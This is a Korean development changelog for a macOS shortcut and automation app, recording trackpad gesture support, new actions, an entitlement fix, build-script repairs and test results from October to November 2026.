* **남은 것** — `FUNCTIONAL_CHECKLIST.md` §8-14 트랙패드 실기 11항목 확인 후 태그 `v1.6.0`.

## 2026-11-09 macos — 순수 로직 액션 14종 (T-211, v1.6 1차)

* **Vision 3종** — `recognizeText`(OCR)·`scanQRCode`(QR)·`recognizeAnimal`(동물) 구현. 입력은 파일 경로 또는 클립보드 이미지이며, 경로를 지정했는데 파일이 없으면 클립보드로 몰래 폴백하지 않고 실패를 알린다.
* **언어·수치·날짜 4종** — `detectLanguage`(NLLanguageRecognizer, `코드 (이름)` 출력), `measurement`(길이·질량·온도·부피 단위 변환, 차원 불일치는 실패), `adjustDate`(Calendar, 입력이 비면 지금), `typeDateTime`(현재 날짜/시간을 지정 형식으로 입력).
* **UI 3종** — `dialog`(텍스트 입력)·`getConfirmation`(확인/취소, `true`/`false` 출력)·`quickLook`(QLPreviewPanel). NSAlert 응답은 테스트에서 주입할 수 있어 UI 없이 검증한다.
* **프로세스·데이터·파일 4종** — `preventSleep`(`IOPMAssertion` 전원 어서션, 앱 종료 시 시스템이 자동 해제), `getDictionary`(JSON/plist·점 표기 중첩 키), `listActions`(선택 가능한 액션만 목록화), `saveOutput`(상위 폴더 생성·덮어쓰기/덧붙이기).
* **설정 UI** — `NextActionSettingsView`가 액션별 입력만 보여준다(이미지/파일 피커, 단위·날짜·모드 피커). en/ko 57키 추가.
* **테스트** — `NextActionsTests` 37건(순수 로직·실패 경로·엔진 배선). unit **651건 0실패**(2 skip).
* **결과** — 구현 **59→73**, planned **92→78**. 카탈로그 UI의 "준비 중"은 79종.

## 2026-11-09 macos — 카탈로그 정직성 (T-210, v1.6 1차)

* **시스템 프리셋 중복 7종 승격** — 카탈로그에 "준비 중"으로 보였지만 `시스템` 단계로 이미 실행되던 `screenshot`·`newNote`·`newQuickNote`·`wallpaper`·`wakeDisplay`·`moveToFront`·`darkMode`를 `.implemented`로 승격하고 `SystemActionExecutor`에 위임했다. 이제 개별 액션 행에서 바로 선택·실행할 수 있다.
* **중복 정리** — `takeScreenshot`은 `screenshot`, `clipText`는 `getClipboard`/`setClipboard`와 같은 동작이므로 카탈로그에서 숨겼다(`isCatalogHidden`). 시스템 프리셋 확장 행에서도 승격 7종을 빼 같은 동작이 두 번 보이지 않는다.
* **OneDrive 표시 키 분리** — `.oneDrive`가 `.drive`와 같은 `action.drive` 키를 쓰던 문제를 고쳐 `action.oneDrive`로 분리했다. `.drive`는 "OneDrive (항목 세부사항)"으로 구분한다.
* **실행·설정 배선** — `ActionExecutor`가 승격 7종을 시스템 동작으로 실행하고, 배경화면·앱 전면으로는 `step.target`의 경로/번들ID를 파라미터로 넘긴다. 단계 설정은 `SystemPromotedActionSettingsView`가 파일·앱 피커를 제공한다.
* **테스트** — `ActionCatalogIntegrityTests`에 승격 매핑·엔진 배선·중복 숨김 가드를 추가하고, `ApexKeyMetadataTests`에 표시 키 유일성 검사를 추가했다. unit **614건 0실패**(2 skip).

## 2026-11-08 macos — 트랙패드 실기 심화 (v0.33.1, 실기 피드백 3건)

* **방향 뒤집힘 수정(근본 원인)** — 비공개 프레임워크의 `normalized.pos.y`는 **아래가 0, 위가 1**이다. v0.33은 "위로 밀면 y가 작아진다"고 가정해 **위로 밀면 볼륨이 내려가고**, 미리보기 점은 손가락 반대로 움직였다. 실제로 동작하는 Jitouch의 스와이프 판정(`py - startY > 0 → Up`)으로 방향을 확정하고 다음을 함께 뒤집었다.
  * `EdgeSliderRecognizer`: `movement = position - lastPosition` (위 = 증가).
  * `GestureRecognizer`: `dy > 0 → .up`.
  * `EdgeZone`: top/bottom 띠와 팜 리젝트(하단 = `y < 0.15`)를 좌표계에 맞게 교정.
  * `TrackpadView`: 미리보기 점을 `1 - y`로 그려 손가락과 같은 방향으로 이동.
  * 리플레이 fixture(위로 밀기)도 y 증가 방향으로 교정 — 테스트가 잘못된 방향을 고정하고 있었다.
* **두 손가락이 띠에 안 들어가던 문제** — "모든 손가락이 띠 안"을 요구해 손가락 굵기만큼 벌어지면 두 손가락 규칙이 사실상 발동하지 않았다. **평균 위치가 띠 안**이면 인정하고, 손가락 간격은 `fingerSpread`(10%)까지만 허용한다(손바닥 오탐 상한). 미리보기에는 기준 띠 + 옅은 허용 띠를 함께 그렸다. 기본 에지 폭 12% → **15%**.
* **너무 예민하던 체감** — 1스텝을 12% → **14% 이동**으로 늘리고, 한 프레임에 **최대 1스텝만** 내보내도록 바꿨다(기존 최대 3스텝 점프). 남은 누적분은 쿨다운(기본 250ms → **120ms**) 간격으로 이어서 소화해 빠른 스와이프도 부드럽게 따라온다. 시작 임계 6% → **7%**.
* **방향이 안 보이던 문제** — 볼륨 HUD에 **▲/▼** 표시를 추가하고, 미리보기 카드에 "↑ 위로 밀면 볼륨 업 · ↓ 아래로 밀면 다운"을 상시 표시한다(반전·가로 에지 문구 포함).
* **기본값 보정 마이그레이션** — `pref.trackpad.tuningVersion`으로 **한 번만** 적용한다. v0.33 시드 기본값(12%/6%/250ms/감도 1.0/반전 없음)과 **완전히 같은 규칙만** 보정하고, 사용자가 값을 만진 규칙은 통째로 건드리지 않는다.
* 검증: unit **609건 0실패**(2 skip, 트랙패드 36건 — 인식기 23·리플레이 3·저장 10) · 빌드 게이트 0/6a~0/6c 통과 · i18n **1241키 ko/en 일치** · 실기 판정 항목은 `FUNCTIONAL_CHECKLIST.md` §8-14(11항목)로 갱신.

## 2026-11-08 macos — 트랙패드 제스처 (v0.33, T-196~T-208, `E-MAC-TPAD-xxxx`)

* **입력 소스 추가** — 에지 슬라이더(오른쪽 에지 두 손가락 ↑↓ → 볼륨) + 탭·스와이프 → 워크플로우·단축키·**메뉴 항목**·시스템 액션. `Sources/ApexKey/Trackpad/`에 격리하고 **기본 꺼짐**. 사이드바 `도구` 섹션의 워크플로우 아래·자동화 위에 "트랙패드" 스테이션.
* **비공개 프레임워크 격리 (`E-MAC-TPAD-1001~1010`)** — `/System/Library/PrivateFrameworks/MultitouchSupport.framework`를 `dlopen`/`dlsym`으로만 사용. 링크하지 않는다. 패밀리/디바이스 ID 조회 심볼은 macOS 26/27에서 SIGSEGV(스파이크 실측)라 **이름조차 소스에 두지 않는다.** 프레임 구조체는 96바이트 가정 + 좌표 범위 자기검증, 30프레임 연속 불일치 시 기능만 끄고 앱은 계속 동작.
* **새 권한 없음** — 읽기는 TCC 불필요, 스크롤 억제(`CGEventTap`)·키 합성은 기존 **Accessibility** 재사용. Input Monitoring은 요구하지 않는다. 엔타이틀먼트 변경 0(Apple Events 1개 유지).
* **경계 가드 `scripts/check-trackpad-boundary.py`** — 금지 심볼·비공개 API 격리·Input Monitoring 0·엔타이틀먼트 불변·내부 타입 참조 범위를 검사하고 `build_and_run.sh` 게이트 **0/6c**로 연결.
* **인식 규칙** — 에지 폭 12% · 시작 임계 6% · 1스텝 12% 이동 = 볼륨 1/16 · 쿨다운 250ms · 하단 15% 팜 리젝트 · 활성 중에만 스크롤 억제(3회 타임아웃 시 억제 포기). ⌥를 누른 채 입력하면 이번 한 번은 실행하지 않는다.
* **저장** — `pref.trackpad.*` UserDefaults JSON. **SwiftData 스키마 무변경**. 첫 실행 기본 규칙 1개를 시드하고, 사용자가 지우면 다시 만들지 않는다(플래그).
  * 회귀 발견·수정: 로드 중 저장 가드(`isLoadingTrackpad`)가 시드 저장까지 막아 **재시작하면 기본 규칙이 사라지고 플래그만 남아 재시드도 안 되던 버그.** `TrackpadConfigStoreTests` 8건으로 재시작·삭제·손상 JSON·**구버전 버그 상태 복구**를 고정.
  * **구버전 상태 복구**: `didSeed=1`인데 저장된 배열이 아예 없으면(위 버그로 만들어진 상태) 다시 시드하고 즉시 저장한다. 사용자가 직접 비운 경우는 빈 배열(`[]`)이 저장되어 디코드되므로 재시드하지 않는다 — 두 경우를 구분한다.
* **시스템 액션 15→23** — 볼륨 올리기/내리기(`SystemVolume` 공유) + 사용자 승인분 6개: 스크린샷(`screencapture -i`)·새 메모(Notes)·빠른 메모(fn+Q 합성)·배경화면(`setDesktopImageURL`)·화면 깨우기(`caffeinate -u`)·앱 전면으로(실행 중이면 activate, 아니면 실행). 미구현 6개(집중모드·잠자기 방지·최근 항목·AirDrop·블루투스·Wi-Fi)는 목록에 비활성으로만 표시.
* **메뉴 항목 실행은 기존 자산 재사용** — `MenuEnumerator.performAction`. Safari › 보기 › 번역 › 한국어로 번역 같은 항목을 워크플로우/단축키 없이 제스처에 직접 연결한다. 대상 앱 실행 중 + Accessibility 필요, 실패는 토스트로 사유 표시.
* **UI** — 라이브 미리보기(30Hz 스로틀·최신 프레임 코얼레싱), 상태·권한 카드(Input Monitoring은 "불필요"로 명시), 규칙 목록, 고급 패널. `+`는 선택 시트 → 슬라이더/제스처 상세 시트(위치·손가락·감도·반전·인식·억제 / 종류·방향·반복·실행 대상·앱 범위). 볼륨 HUD는 0.8초 후 페이드.
* **에지 케이스 수정** — 레이아웃 불일치로 브리지가 스스로 멈출 때 스크롤 억제가 켜진 채 남아 **스크롤이 영구히 막힐 수 있던 경로**를 알림 구독으로 닫았다(억제 해제 + 상태 `.unavailable`).
* 검증: unit **601건 0실패**(2 skip, 신규 28건 — 인식기 18·리플레이 3·저장 7) · 10,000프레임 처리 < 1초(실측 ~0.02초) · `check-localizable`·`check-version`·경계 가드 통과 · i18n **1237키 ko/en 일치**.
* **남은 확인(사용자 30초)** — `docs/FUNCTIONAL_CHECKLIST.md` §8-14: 실기 우측 에지 감도·스크롤 억제 체감·⌥ 건너뛰기·제스처 실행·메뉴 실행·재시작 후 유지.

## 2026-10-17 macos — 터미널에서 열기 (T-195, `E-MAC-TERM-81xx`)

* **신규 액션 `openInTerminal`** — 파인더에서 고른 폴더를 iTerm2/터미널에서 연다. 카탈로그 essential 1종 추가(153→154).
* **Finder 경로는 AppleScript(Finder 자동화)로 읽는다** — `Services/FinderPathProvider.swift`. `target of front window`(현재 창 폴더) + `selection`(선택)을 **NUL 구분자 한 번의 스크립트**로 받는다(경로에 `\n`이 들어갈 수 있어 줄바꿈 구분은 unsafe). 초판의 AX 구현은 **폐기** — 실측 결과 이 macOS의 Finder 창은 현재 폴더를 `AXDocument`로 주지 않고(`kAXErrorNoValue(-25212)`) 행/셀에는 `AXURL`·`AXDocument`·`AXFilename` 속성이 **없어** 절대 경로를 만들 수 없다. 얻을 수 있는 것은 폴더 표시 이름(`AXTitle`="Files")과 파일 이름뿐이었다.
* **근본 원인 수정 — 하드닝 런타임 자동화 엔타이틀먼트 누락 (`E-MAC-TERM-8101`, 프로젝트 전역)** — `ENABLE_HARDENED_RUNTIME: YES`인데 `com.apple.security.automation.apple-events`가 없어 AppleEvent 전송이 **사용자 프롬프트 없이** `-1743`(`errAEEventNotPermitted`)으로 거부되고 있었다. tccd 로그의 결정적 증거: `Policy disallows prompt for com.borasarang.ApexKey; access to kTCCServiceAppleEvents denied` — **요청이 TCC에 도달조차 못 했다.** 신규 `Sources/ApexKey/ApexKey.entitlements`(`<true/>` — 문자열 `"YES"`는 invalid entitlement로 실패) + `project.yml`의 `CODE_SIGN_ENTITLEMENTS`.
  * **파급 범위(같은 원인으로 조용히 깨져 있던 기능)**: System Events 메뉴 클릭(T-187·T-194 타일링), AppleScript/JXA 액션, 새 탭 열기. 프로브 실측: 엔타이틀먼트 이전 `System Events`·`Finder` 둘 다 `-1743`, 이후 둘 다 성공. T-194가 "Finder 경유 타일링 실패 → NSScreen 우회"로 남긴 우회는 **원인을 잘못 짚은 것이 아니었지만 진단이 틀렸다** — 권한은 있었고 엔타이틀먼트가 없었다.
* **`NSAppleEventsUsageDescription` 문구 확장** — "다른 앱의 메뉴 명령" → "파인더·터미널 등 다른 앱을 제어"(실제 사용 범위 반영, `project.yml` + `Info.plist` 동기화).
* **규칙: 선택 우선 → 현재 창** — 선택에 폴더가 있으면 그 폴더, 파일만 있으면 상위 폴더, 선택이 없으면 현재 창 폴더 (`resolveFolder` 순수 함수 + 테스트 5건).
* **여는 방식** — 새 창은 `NSWorkspace.open(_:withApplicationAt:)`(터미널 앱이 폴더 열기를 직접 처리 → **Automation 권한 불필요**), 새 탭은 AppleScript(`create tab`/`do script` → 권한 필요, 실패 시 사유 토스트).
* **저장 스키마 무변경** — `Models/TerminalOpenConfig.swift`(`appBundleID`·`openInNewTab`)를 `actionParameters` JSON에 저장, 관대 디코딩 유지 (E-MAC-STORE-5008).
* **중복 제거** — `Utils/AppleScriptLiteral.swift` 신설, `MenuEnumerator.appleScriptQuoted` 위임.
* UI: `Views/StepSettings/TerminalOpenSettingsView.swift`(앱·방식·경로 + 안내) + `StepSettingsView` 라우팅. i18n 19키 추가 후 1키 추가(1013→1033, ko/en 일치) — 파인더 경로 읽기에 자동화 승인이 필요하다는 사전 안내.
* 검증: unit **573건 0실패**(3 skip, 신규 21건) · smoke 75건 0실패 · `check-localizable` 통과 · 클린빌드 **신규 경고 0**(기존 AppIcon/Combine/NSEvent 경고 4건만, 이번 변경과 무관) · AppleScript는 `osacompile`로 문법 검증 · **라이브 실측** `folder=/Users/lee/Documents/Files/Qwen2.5-32B`(선택 우선 규칙 일치).
* **문서 정정** — STATUS의 카탈로그 수치가 코드 실측과 어긋나 있었다(문서 162/구현 59 ↔ 코드 153/51). 실측값으로 정정: **154종 / 구현 52 / 스텁 3 / 미구현 99**.
* **워크플로우 1건을 사용자 저장소에 직접 등록 (사용자 요청)** — 앱에서 30초에 만들 수도 있지만 사용자가 직접 수정을 선택. 작업 순서: **ApexKey 종료 → `sqlite3 .backup` + 파일 복사 백업 → 실제 행(Z_PK=25) 대조 → 삽입 → 검증 → 앱 재시작**.
  * 등록 내용: 이름 `터미널에서 열기`, 단계 1개(`openInTerminal`, `target=""`=파인더에서 읽기, `TerminalOpenConfig{appBundleID: com.googlecode.iterm2, openInNewTab: false}`), 단축키 **⌥⌃T**(keyCode 17 / modifiers 6144 = Carbon ⌥2048+⌃4096 — 기존 앱 콤보와 충돌 없음, ⌥ 단독 글로벌 핫키 5종과도 무관).
  * **이후 사용자가 UI에서 자기 단축키로 변경** — 2026-10-17 저장소 실측: `ZHOTKEYKEYCODE=14`·`ZCOMBOMODIFIERS=2048`·`ZCOMBODISPLAYSTRING=⌥E`(⌥E), 터미널 앱은 자동(iTerm2 우선)으로 정리, `ZRUNCOUNT=4`. 즉 등록값은 초깃값일 뿐이고 **단축키는 사용자 선택**이다.
  * blob은 **Swift `JSONEncoder`로 생성**해 삽입했다. 손으로 흉내내면 `\/` 이스케이프·Data→base64·`.sortedKeys` 순서·UUID 대문자에서 틀린다. **대조군 검증**: 기존 행(Z_PK=25)을 같은 인코더로 재현해 DB 텍스트와 **바이트 단위 일치**를 확인한 뒤 실제 blob을 생성했다.
  * 삽입 중 **`X''` 인자 순서를 컬럼 순서와 한 칸 어긋나게 넣어 `ZPERMISSIONSDATA`↔`ZSTEPSDATA`가 뒤바뀌었다.** 검증 SELECT에서 즉시 발견해 UPDATE로 정정하고 4개 blob 전부 hex 일치를 재확인했다. (교훈: 정적 리터럴 나열은 이름 있는 바인딩보다 틀리기 쉽다 — 검증 SELECT가 없었으면 "손상된 단계"로 남았다.)
  * 백업/복원: 백업은 `$TMPDIR/opencode/apexkey-store-backup-20261017-195541/`(일회성, 저장소 밖). 복원은 앱 종료 후 `cp …/default.store.copied "$HOME/Library/Application Support/com.borasarang.ApexKey/default.store" && rm -f …/default.store-wal`.
  * ✅ **사용자 실동작 확인 완료(2026-10-17)** — 앱 로그로 실측: `Qwen2.5-32B`·`Google LiteRT-LM`·`Desktop`(선택 1건), `/Users/lee/Documents/Files`(선택 0건 — 현재 창 폴더). 사용자는 단축키를 **⌥E**로 바꿔 사용 중(등록 시 제공값은 ⌥⌃T). §8-13의 나머지 7항목(파일 선택→상위 폴더, 터미널 앱 변경, 새 탭, 권한 거부, 특수문자 경로, iTerm2 종료 상태, 엔타이틀먼트 영향권 회귀)은 **미확인으로 체크리스트에 남긴다** — 확인된 것만 ✅로 적는다.
* **빌드 스크립트 결함 수정 (`E-MAC-BUILD-0001`)** — `build_and_run.sh` 4단계의 `mdls`가 **Spotlight 인덱싱이 꺼진 머신에서 항상 exit 1**을 내고, `set -e` 때문에 스크립트가 **5단계(앱 종료·재시작) 전에 조용히 종료**됐다. 실측: `mdutil -s /` = `Indexing and searching disabled`, 수정 전 실행에서 pid가 바뀌지 않음(10-16 시작 프로세스가 계속 실행). → `mdls` 실패를 삼키지 않고 `PlistBuddy` 대체 읽기 + 실패 시 경고 후 **재시작은 항상 진행**. 수정 후 재시작 확인(신규 PID).

## 2026-10-15 macos — 워크플로우 3종 (T-187 메뉴 피커·T-188 특정앱 열기·T-189 최소화)

* **T-187 메뉴 명령 피커 (T-036 실구현)** — `Views/StepSettings/MenuCommandSettingsView.swift` 신규. 앱 피커 → 메뉴 트리 선택으로 `target=번들ID`+`title`+`menuPath` 저장. `StepSettingsView`에 `.menuCommand` 배선. `MenuCommandSelection.apply` 순수 로직 + 테스트 2건.
* **T-188 특정 앱으로 열기** — `Models/FileOpenConfig.swift` (`actionParameters` JSON, Step 필드 추가 없음). `ActionExecutor.openFile(path:withApp:)` + `ExecutionEngine.executeFile` 신설. 파일 설정에 앱 번들ID 입력란. 테스트 3건.
* **T-189 최소화** — `SystemActionType.minimizeFrontWindow` 추가 (8→9, `Services/SystemActionExecutor.swift:5`). 전면 앱에 ⌘M. 카운트 테스트 갱신.
* 검증: unit **544건 0실패**(3 skip, 신규 7건) · `check-localizable` 통과 · i18n **1007키** · 클린빌드 신규 경고 0 (기존 AppIcon/Combine/NSEvent 경고만).
* **T-190 순서 변경** — 아래 화살표가 제자리로 돌아오던 버그(move([i],i+1)는 무연산, 실측) 수정 → index+2. 햄버거 드래그 정식 구현(draggable+dropDestination, 편집모드만, 블록행 포함). StepReorder 순수 로직 + 테스트 3건. JXA 1건은 전수에서만 실패·격리 통과하는 기존 환경성 flake.
* **T-191 새 워크플로우 버튼 헤더 이동** — 목록 상단 파란 버튼을 헤더(워크플로우 타이틀 우측)로 이동. `ShortcutStationView.swift` header.
* **T-192 워크플로우 목록 드래그** — 카드 드래그로 리스트 순서 변경. 순서는 스키마 변경 없이 `pref.shortcutOrder`(UserDefaults ID 배열)에 영속, 로드 시 복원. `ConfigStore+ShortcutOrder.swift` + `ShortcutOrderTests` 3건. 검증 550건 0실패.
* **T-193 새 자동화 버튼 헤더 이동** — T-191과 동일. 목록 상단 버튼을 헤더 우측으로, 빈 상태 버튼은 유지 (비어 있을 땐 두 곳). `AutomationBrowserView.swift` header.
* **T-194 윈도우 타일링 프리셋 6종** — 좌/우 40·50·60. `SystemActionType` 9→15종, `WindowTiling.script` 생성 + 테스트 2건. 첫 배포에서 Finder 경유로 실패(E-MAC-SYS-8007) → 화면 크기는 `NSScreen`으로 구해 숫자로 주입, 스크립트는 System Events만(메뉴 명령과 동일 권한 경로). 검증 552건 0실패 · i18n 1013키.
* IINA 시나리오: ① launchApp ② 파일+앱 지정 ③ 메뉴/AppleScript ④ 최소화, 사이 `wait` 권장. ③ 실메뉴 선택은 접근성 권한 + 앱 실행 필요.

## 2026-10-14 macos — 리뷰 5패스 반영 (싱크·기능·성능·UI·리팩터)

* **싱크** — 웹사이트 히어로 ⌥A, README(한영) 즉시 전송·메뉴 단축키표 통일,
  체크리스트 §8-1에 ⌥;/⌃⌥D행 추가·구문 갱신.
* **기능** — Hub 최신행·repeat 원천 일치(`lastExecutedBindingID` 갱신+삭제 정리),
  Hub 팔레트 열기 front 보장, 설정/온보딩 테스트 버튼 `.togglePalette` 통일,
  핫키 3종 `@Published`, HUD 푸터 ⌥S, Hub 패널행 ⌥A, 전송 이관 keyCode 비교,
  그리드 세대 카운터+필터-빈 닫힘, 재조회 동명 근접 선택, 자사 nil 가드.
* **성능** — 목록 필터 1회 평가+배지 카운트 주입, 행 아이콘 `AppIconCache` 재사용.
* **UI** — Hub 단일-필 키캡+hover+이름 볼드+편집 툴팁+설정탭 배지, EN 잘림 방지,
  필터-빈 토스트 구분.
* **리팩터** — `shouldCloseFrontWindow`·`onToggle`·`filteredVisibleApps` 추출,
  `launchBindings` 단일화, `postClick` 폴딩, `HubMetrics`, 데드 키 2종 삭제.
* 검증: unit **537건 0실패**(스킵 3), i18n **1000키 일치**, 가드 통과.

## 2026-10-14 macos — 메뉴 Hub·아이콘 그리드 개선·단축키 기본값 변경

* **메뉴 Hub** (`Views/MenuHubView.swift`, `AppDelegate+Hub.swift`) — 좌클릭
  메인창 토글 폐지 → PickBeon식 실행/설정 2탭 팝오버(360×512, transient).
  우클릭 레거시 메뉴 유지. "열기" → "메인 창 열기 ⌘O" open-only 개명.
  행: 명령 팔레트(⌥')/메뉴바 아이콘 보기(⌥])/클립보드 기록(⌥;)/
  메뉴 단축키표(⌥S)/메인 창 열기/새 단축키 + 방금 실행행. 모든 액션 닫기-후-실행.
* **아이콘 그리드** — 유연 열(창 넘침 수정)+긴 이름 말줄임, Esc 닫기
  (`KeyCapablePanel.onEscape`), AXPress 실패 시 CG 좌클릭 폴백(RelayConsole 해결),
  클릭 직전 요소 재조회+이름 검증+죽은 참조 중단(2Set 오발 대응, `[CLICK]` 로그),
  시스템 아이콘 기본 제외+`com.apple.*` 판정+설정 토글, 자사 클릭 → Hub.
* **토글 통일** — 그리드·팔레트·메뉴 단축키표 key일 때만 닫고 가려진 창이면 앞으로
  (`togglePanel` 규칙, `.togglePalette` 신설).
* **한글명** — Menu HUD → 메뉴 단축키표, Instant Send → 즉시 전송 (영문 유지).
* **앱 목록** — "단축키 설정됨만" 툴바 토글(⌘ 아이콘)+검색 점프 존중.
* **단축키 기본값** — 사용자 구성으로 교체 (⌥A/⌥'/⌥;/⌥S/⌥], 전송·반복 유지).
  팔레트 힌트 실시간화, 리셋 버튼 자동 추종, README(한영)·웹사이트·체크리스트 교체.
* 검증: unit **537건 0실패**(스킵 3), i18n **1000키 일치**, 가드 통과.
  `MenuHubTests` 4건·분류/기본값 테스트·`bindings(for:)` 필터 테스트 추가.

## 2026-10-13 macos — v1.5.0 키캡 표시 방법 + 지정됨 강조 (T-185·T-186)

* **키캡 6종 선택** (`Models/KeycapStyle.swift`, `Views/Common/KeycapView.swift`) —
  Mac-Keycap-Studio 이식: 기호만/대문자약어/기호+대문자(추천)/소문자/기호+소문자/한줄병기.
  PNG 없이 코드 렌더라 라이트/다크·fontScale·커스텀테마 대응. 설정 일반탭 Picker + 샘플 미리보기.
  `KeyboardUtil`·`MenuItem` 토큰화, 기존 `joined()`는 로그·폴백 유지. 검색 5곳 정규화(`cmd`→`⌘`).
* **지정됨 강조** — `KeycapView.highlighted`: 본래 단일 캡슐 붙여쓰기 + 엑센트색.
  앱상세·설정·온보딩·워크플로우·자동화·에디터 + 목록 `⌘N` 뱃지 강화. 기능 추가 아님(마찰 개선).
* 검증: unit 525건 0실패(스킵 3), i18n 967키 일치, 가드 통과, 신규 파일 클린 빌드 경고 0

## 2026-10-06 macos — v1.4.1 디버그 패널 릴리스 노출 수정

* 우클릭 메뉴 "디버그 로그" + 실패 토스트 탭 연결을 `#if DEBUG` 게이트 —
  DMG 배포본에 내부 로그 UI가 노출되던 문제 수정
* Debug/Release 양쪽 컴파일 확인. 검증: unit 515건 0실패(스킵 3)

## 2026-10-06 macos — v1.4.0 메뉴바 아이콘·온보딩·설정 탭 (PLAN_v0.29·v0.30)

* **메뉴바 아이콘 그리드** (`Services/MenuBarIconEnumerator.swift`, `Views/MenuBarIconsGridView.swift`) —
  MenuBarAgent AXGroup 아래 시스템 아이콘 + 앱별 extras 열거, `AXPress` 클릭 + 포인터 워프,
  `⌥⌘]` 예약 핫키 + 메뉴바 메뉴 진입점 + 설정(행당 개수·클릭 뒤바꿈) + 온보딩 6행.
  Safari WebContent AX IPC(개당 ~1.5초) 블로킹 → 병렬 `enumerateAsync` + stale-while-revalidate 캐시 + 예열
* **Menu HUD 드릴인 + 포인터 앵커** (M-01) — 서브메뉴 제자리 전개 + breadcrumb 점프/← 복귀,
  플로팅 창 포인터 adjacent 배치 (`Services/MenuHUDAnchor.swift`)
* **Option 대체항목 제거** (M-02) — AX 실측 결과 마커 없음 → 직전 형제 휴리스틱, HUD 표시만 적용
* **시스템 단축키 충돌 3지선다** (M-04) — symbolic hotkeys 읽기 + 경고→저장 강행/다른 키/취소
* **실패 토스트** (M-05) — `runMenuItem`·그리드 클릭 실패 시 원인 표시
* **첫 실행 가이드** (M-06) — 권한 + 단축키 6종 확인/수정, Settings와 동일 저장 경로
* **설정 8탭** (v0.30) — 기능별 탭 + 도움말 카드(뭐고·언제·이렇게), 기록 시트 6→1 통합,
  GroupBox 카드 + 칩/▶ 직접 실행/↺ 복원 행, 숫자-컨트롤 우측 배치
* 검증: unit 515건 0실패(스킵 3), 가드 통과, 신규 파일 클린 빌드 경고 0

## 2026-10-05 macos — v1.3.0 단계 설정·시스템 프리셋 재설계

* 입력칸이 창 하단을 채우고 입력칸만 스크롤 (창 480×680 고정, 이중 스크롤 제거).
  `GrowingTextEditor` 채우기 모드 + 스크립트 4종 fill 레이아웃 (`Views/StepSettings/`)
* 시스템 단계 = 프리셋 8종 선택지 (`SystemPresetPickerView`). 스크립트 표시·수정·
  UserDefaults 오버라이드 삭제, lock 기본값 폐지, 미선택 시 테스트 비활성화
* 카탈로그에서 시스템 프리셋 8종 개별 추가 (System 단독 행 제거, 검색 지원)
* 바깥 "시스템 프리셋 추가" 다이얼로그 + `addPresetShortcuts` 삭제,
  Android 미러 완전 삭제 (enum·실행·scrcpy 리소스·테스트·문자열),
  죽은 `ActionDetailView` + `SystemScriptEditorView` 삭제
* 변수 이름 지정, 파일 찾아보기 부활. 자동화는 시간·폴더·배터리·충전기만 노출
* 새 단계 테스트 버튼 즉시 활성화 (로컬 드래프트 + write-through),
  XCTest 중 합성 이벤트 전송 차단 (입력창 오염 회귀 테스트 포함)
* 제품 정의 README에 명문화 (AI 액션 미제공)
* 검증: 현지화·버전 가드 통과, unit 전수 통과

## 2026-10-02 macos — ① 클립보드 히스토리 + ② Conflict palette

### ① 클립보드 히스토리 (⌘⇧V)
* 기록 저장소 (`Services/ClipboardHistory.swift`) — 텍스트/이미지/파일 3종,
  100건·30일·이미지 5MB·총 200MB 상한, 비번 앱 제외, 썸네일 분리 보관
* 변경 감시 (`Services/ClipboardMonitor.swift`, 0.5초 폴링, 자기 쓰기 제외)
* 팔레트 클립보드 모드 — 고정됨/최근 섹션, 이미지 인라인 확대 미리보기,
  ↩ 붙여넣기·⌥↩ 복사만·⌘1–9·⌘P 고정·⌫ 삭제 (NSEvent 처리)
* `⌘⇧V` 예약 등록 + 설정 변경 UI. 테스트 7건
* 테스트 조용화 — XCTest 중 콘솔 print 생략 (`Logger.isTestRun`),
  Finder 실클릭 2건은 `APEXKEY_LIVE_UI_TESTS=1`에서만 실행

### ② Conflict palette (공유 단축키)
* 항목 간 중복 허용 — Carbon 등록은 첫 소유자만, 나머지는 공유 항목
  (`setShortcutCombo/addBinding/setLaunchBinding`, 해제 시 소유권 이전)
* 발화 시 고정→1건→선택패널 순 해결 (`Services/HotKeyConflict.swift`),
  선택 패널 + ⌘↩ 고정 (`Views/ConflictPaletteView.swift`)
* 레코더에 공유 안내 상태 추가 (예약 핫키는 여전히 거부). 테스트 3건 + 기존 2건 새 계약 반영
* 검증: unit 464건 0실패(스킵 3). 1회 flaky 실패 후 재실행 그린 (원인 미특정)

## 2026-10-02 macos — ③ Instant Send 실동작 (⌃⌥D)

* Safari 등에서도 되도록 ⌘C 캡처 방식 (저장→⌘C→대기→읽기→원복,
  `Services/InstantSend.swift`). 파일 선택은 경로 합산 전달
* `⌃⌥D` 예약 등록 + 설정 변경 UI, 전송 팔레트 모드(받은 내용 카드 + 대상 목록)
  (최초 기본값 ⇧⌥D는 기존 단축키와 충돌나 ⌃⌥D로 변경, 저장분 자동 이관)
* 워크플로우에 외부 입력 주입 (`executeWithDetail(input:)` + `executeShortcutWithInput`)
* 검증: unit 464건 0실패(스킵 4)
* 참고: `testVerifyAndroidMirrorNoDeviceFailsGracefully`가 무선 ADB 도달 시
  간헐 실패 — 기존 환경 의존 flake이며 본 변경과 무관 (재실행 그린)
* 수정: Instant Send 클립보드 원본 보관에서 `NSPasteboardItem.copy()` 크래시
  (NSCopying 미준수) → 타입별 Data 저장/복원으로 변경

## 2026-10-02 macos — 커맨드 팔레트 개편 (중앙 표시 + 기본 섹션 + 앱 기록)

* 열 때마다 화면 중앙 배치 + 행 수에 맞춰 창 높이 조절 (`AppDelegate+PaletteHUD`)
* 빈 입력 기본 화면: 최근 사용(워크플로우+앱 혼합, 지우기 포함) / 자주 쓰는 워크플로우
  (`runCount` 순) / 자주 쓰는 앱 / 명령 섹션 (`CommandPaletteView`)
* 앱 실행 기록 신규 (`Services/PaletteAppRecents.swift`, UserDefaults 영속).
  앱行 ID를 `bundleID` 기준으로 고정해 선택 하이라이트 안정화
* 지우기는 앱 기록 삭제 + 워크플로우 최근 표시 기준시각 갱신 (통계 `lastRunAt` 유지,
  이후 실행분부터 재노출)
* i18n `palette.section.frequent_shortcuts/frequent_apps` (ko/en)
* 검증: unit 454건 0실패(스킵 2, 신규 3건 포함)

## 2026-10-02 macos — 팔레트 창 깨짐 수정 (고정 크기 + 중앙 배치)

* 동적 높이 계산이 섹션 헤더를 빼먹어 아래 행이 잘리던 문제 → 560x400 고정,
  목록은 내부 스크롤. 입력 중 창이 움직이지 않음
* 창 생성 시 titled→borderless 마스크 교체로 frame/content가 어긋나 오른쪽이
  잘리던 문제 → 처음부터 borderless로 생성
* 열 때마다 `visibleFrame` 정중앙 배치 (메뉴바/Dock 제외 기준)
* 앱 행에 실제 앱 아이콘 표시 (`Utils/AppIconCache.swift`, bundleID 캐시, 없으면 기존 심볼 폴백)

